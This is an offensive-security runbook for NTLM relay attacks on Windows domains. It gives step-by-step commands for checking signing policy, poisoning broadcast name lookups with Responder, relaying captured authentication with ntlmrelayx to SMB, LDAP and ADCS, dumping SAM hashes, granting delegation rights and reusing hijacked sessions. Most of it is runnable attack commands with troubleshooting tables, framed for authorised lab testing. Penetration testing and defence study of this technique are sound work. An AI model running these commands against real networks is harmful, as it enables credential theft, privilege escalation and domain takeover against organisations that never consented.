> **Purpose:** NTLM relay is a race you win by controlling the network in the middle. Poison a broadcast name lookup, make a Windows host authenticate to you, and forward that authentication to a service that accepts it. The whole play depends on two conditions: the victim trusts your answer, and the relay target does not require SMB signing, LDAP signing or channel binding. Check both before you poison anything.

## Detect the conditions

### Step 01 — Map signing and name-resolution exposure

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sudo nmap --script smb2-security-mode -p 445 <TARGET_IP>
netexec smb <INTERNAL_SUBNET> -u '' -p '' --gen-relay-list relay-targets.txt
cat relay-targets.txt
```

```bash
# LDAP signing and channel binding are server-side policy; read them over LDAP
ldapsearch -x -H "ldap://<DOMAIN_CONTROLLER_IP>" -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b "" -s base "(objectClass=*)" supportedControl
```

**Look for:** `Message signing enabled but not required` on hosts in `relay-targets.txt`, and an LDAP server that does not enforce signing or channel binding.
**Decision:** a host with signing not required → SMB relay is viable (Step 05). LDAP without signing → delegation or ACL relay may be better (Step 06). Everything requires signing → only HTTP/ADCS relay remains (Step 07); move on if no CA is exposed.
**Next:** Step 02.
**Common mistake:** relaying to a Domain Controller and wondering why SMB signing blocks it. DCs sign SMB by default; member servers and workstations are the usual targets.
**Evidence:** the `smb2-security-mode` output, `relay-targets.txt`, and the LDAP policy you checked.

### Step 02 — Watch the broadcast traffic before poisoning

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sudo tcpdump -i <INTERFACE> -n -c 50 'udp port 5355 or udp port 137 or udp port 5353'
sudo responder -I <INTERFACE> -A -v
```

**Look for:** LLMNR (`5355`), NBT-NS (`137`) and mDNS (`5353`) queries for names that do not resolve, and NTLM challenge/response pairs in the Responder analysis output.
**Decision:** queries appear and hosts answer with NTLM → poisoning will produce hashes (Step 05). No traffic → the segment may already resolve everything through DNS; try a different VLAN or fall back to a coercion trigger.
**Next:** Step 03.
**Common mistake:** poisoning in a quiet segment and assuming the tool is broken. Confirm there is traffic to capture first.
**Evidence:** the capture summary and the names being requested.

### Step 03 — Configure Responder for relay, not cracking

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sudo cp /etc/responder/Responder.conf /etc/responder/Responder.conf.bak
sudo sed -i 's/^SMB = On/SMB = Off/; s/^HTTP = On/HTTP = Off/' /etc/responder/Responder.conf
grep -E '^(SMB|HTTP) =' /etc/responder/Responder.conf
```

**Look for:** `SMB = Off` and `HTTP = Off`. Responder keeps poisoning LLMNR/NBT-NS/mDNS but stops terminating SMB and HTTP, so those connections pass to the relay listener.
**Decision:** both servers are off → Step 04. They stay on → Responder will capture the hash itself and the relay receives nothing.
**Next:** Step 04.
**Common mistake:** running Responder with its SMB server enabled, then starting `ntlmrelayx` on the same port. The relay never sees a connection and the captured hash is useless for relay.
**Evidence:** the edited config and the two `Off` lines.

## Poison and relay

### Step 04 — Start the relay listener first

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
impacket-ntlmrelayx -tf relay-targets.txt -smb2support -of /tmp/relay-loot
```

```bash
# optional: keep relayed sessions usable through a SOCKS proxy instead of dumping at once
impacket-ntlmrelayx -tf relay-targets.txt -smb2support -socks -socksport <SOCKS_PORT>
```

**Look for:** the listener reporting `Servers started` and the target list, then `Authenticating connection` when a victim arrives.
**Decision:** a victim arrives and the relay shows `SUCCEED` → the captured identity has admin on the target (Step 05). It shows `STATUS_LOGON_FAILURE` → the account is not local admin there; remove that target and re-run.
**Next:** Step 05.
**Common mistake:** poisoning before the relay listener is up. The authentication attempt is short-lived; a missed connection is gone.
**Evidence:** the relay log for the successful connection, and the output directory it wrote.

### Step 05 — Poison and relay to SMB

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sudo responder -I <INTERFACE> -wv
```

```bash
# in the relay log, each success writes SAM/LSA output
ls -la /tmp/relay-loot
impacket-secretsdump -sam /tmp/relay-loot/<TARGET_HOST>.sam -system /tmp/relay-loot/<TARGET_HOST>.system LOCAL
```

**Look for:** a `SUCCEED` line naming the victim account, followed by SAM hashes or a service-created shell if you passed `-e`/`-c`.
**Decision:** local admin hashes recovered → pass-the-hash with Step 05 output. Relay succeeds but no admin rights → the account is unprivileged on that host; keep the session for enumeration with `-socks`.
**Next:** use the hash or the SOCKS session; then evidence capture.
**Common mistake:** leaving poisoning running after the exercise. Stop Responder and the relay, and note the account you relayed.
**Evidence:** the relay success line, the recovered hash (redacted), and the host it belongs to.

### Step 06 — Relay to LDAP for delegation or ACL rights

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
impacket-ntlmrelayx -t ldap://<DOMAIN_CONTROLLER_IP> --delegate-access -smb2support
# or grant your user rights on the relayed computer
impacket-ntlmrelayx -t ldap://<DOMAIN_CONTROLLER_IP> --escalate-user '<USERNAME>' -smb2support
```

```bash
sudo responder -I <INTERFACE> -wv
```

**Look for:** `Delegation rights modified successfully` or `User <USERNAME> added to the target computer's ACL`, and a computer account created for RBCD.
**Decision:** delegation was granted → request a service ticket with `impacket-getST -spn cifs/<TARGET_HOST> -impersonate Administrator`. The LDAP bind is rejected → signing or channel binding is enforced; this path is closed.
**Next:** use the ticket or the ACL, then evidence capture.
**Common mistake:** expecting `--delegate-access` to work on a user account. It relays a machine account and grants RBCD to the computer it came from.
**Evidence:** the LDAP modification output, and the ticket or ACL that resulted.

### Step 07 — Relay to HTTP and ADCS

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
impacket-ntlmrelayx -t http://<CA_HOSTNAME>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support
```

```bash
sudo responder -I <INTERFACE> -wv
```

**Look for:** a base64 certificate in the relay output after a machine account authenticates.
**Decision:** certificate issued → request a TGT with `impacket-getTGT` (PKINIT) and continue with the AD path. The CA rejects the template → try `Machine`, `User` or the template name you enumerated from the CA.
**Next:** use the certificate, then evidence capture.
**Common mistake:** assuming HTTP relay needs no victim privileges. It needs a machine or user account that the CA will issue a certificate to for the requested template.
**Evidence:** the issued certificate (redacted) and the CA endpoint.

### Step 08 — Keep or use the relayed sessions

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
# with -socks: list and use authenticated sessions
impacket-ntlmrelayx -tf relay-targets.txt -smb2support -socks -socksport <SOCKS_PORT>
proxychains4 -q netexec smb <TARGET_IP> -u '' -p '' --shares
```

**Look for:** a session listed in the SOCKS console and a successful authenticated command through `proxychains`.
**Decision:** the session works → enumerate with the victim's identity. It expires → relayed sessions are not renewable; re-poison and capture again.
**Next:** evidence capture and cleanup.
**Common mistake:** building a long workflow on a SOCKS session that has already timed out. Test with one command first.
**Evidence:** the session entry, the command output and its timestamp.

## Decision tree

| Condition | Do this | Do not |
| --- | --- | --- |
| SMB signing not required | Global relay (Step 05) | Relay to a DC |
| LDAP signing not enforced | LDAP relay (Step 06) | Expect RBCD from a user account |
| CA web enrollment reachable | HTTP/ADCS relay (Step 07) | Skip template enumeration |
| No broadcast traffic | Try a coercion trigger | Keep poisoning a quiet segment |
| Relay says logon failure | Victim is not admin there | Retry the same target |
| Sessions needed later | `-socks` mode (Step 08) | Rely on a stale session |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| No connections reach the relay | Responder still terminating SMB/HTTP | Set both servers to `Off` (Step 03) |
| `STATUS_LOGON_FAILURE` | Victim lacks admin on target | Remove the target, re-run |
| `signing is required` | SMB signing enforced | Walk `relay-targets.txt` for hosts without it |
| LDAP bind rejected | Signing or channel binding | Try HTTP/ADCS instead |
| Hash captured but relay fails | Responder handled SMB itself | Disable its SMB server |
| Relay dies mid-run | Port conflict or duplicate listener | One relay, one poisoning process |

## Evidence

- The signing and LDAP policy output that made the relay possible.
- The poisoned name and the victim account that authenticated.
- The relay success line and the target it reached.
- The resulting hash, ticket, certificate or ACL change (redacted).
- Cleanup: Responder and relay stopped, machine account and ACL changes reverted.

## References

- `man responder`, `impacket-ntlmrelayx -h`, `man tcpdump`.
- Microsoft: SMB signing and LDAP channel binding guidance.
- MITRE ATT&CK T1557.001 — LLMNR/NBT-NS poisoning and SMB relay.

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `impacket`, `netexec`, `responder` and `nmap` help output. No target was contacted, so every step is **Documented**. Signing, channel binding and egress behaviour are environment dependent; Steps 05–08 are **Conditional** and only run on an authorised lab with clear scope.
